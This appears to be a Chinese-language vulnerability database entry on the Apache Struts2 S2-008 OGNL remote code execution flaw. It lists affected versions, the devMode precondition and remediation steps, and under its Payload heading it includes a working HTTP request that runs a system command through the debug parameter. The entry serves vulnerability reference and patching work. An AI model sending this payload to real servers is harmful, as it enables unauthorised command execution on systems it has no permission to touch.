---
title: Struts2 S2-008 远程代码执行漏洞
severity: critical
product: struts2
versions: 2.1.0 - 2.3.1
ports: 8080
keywords: S2-008, rce, ssti, 无需认证, Apache Struts, Struts2, struts2
entry: 添加 debug 参数和 OGNL 表达式
verified: false
sources: WgpSec AboutSecurity · Vuln/middleware/struts2/S2-008.md
---

## 指纹

- Apache Struts
- Struts2

## 漏洞描述

S2-008 涉及多个漏洞，Cookie 拦截器错误配置可造成 OGNL 表达式执行。当 struts2 应用开启 devMode 模式后会有多个调试接口能够直接查看对象信息或直接执行命令。

## 影响版本

- Apache Struts 2.1.0 - 2.3.1

## 前置条件

- 无需认证
- 目标应用开启了 devMode 模式

## 利用步骤

1. 添加 debug 参数和 OGNL 表达式

## Payload

```http
GET /devmode.action?debug=command&expression=(%23_memberAccess%5B%22allowStaticMethodAccess%22%5D%3Dtrue%2C%23foo%3Dnew%20java.lang.Boolean(%22false%22)%20%2C%23context%5B%22xwork.MethodAccessor.denyMethodExecution%22%5D%3D%23foo%2C@java.lang.Runtime@getRuntime(%29.exec(%22id%22)) HTTP/1.1
Host: target:8080
```

## 验证方法

```bash
# 检查命令执行结果
```

## 修复建议

1. 升级 Apache Struts 至 2.3.2+
2. 生产环境禁用 devMode
3. 对 Cookie 名称进行严格过滤

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/middleware/struts2/S2-008.md`
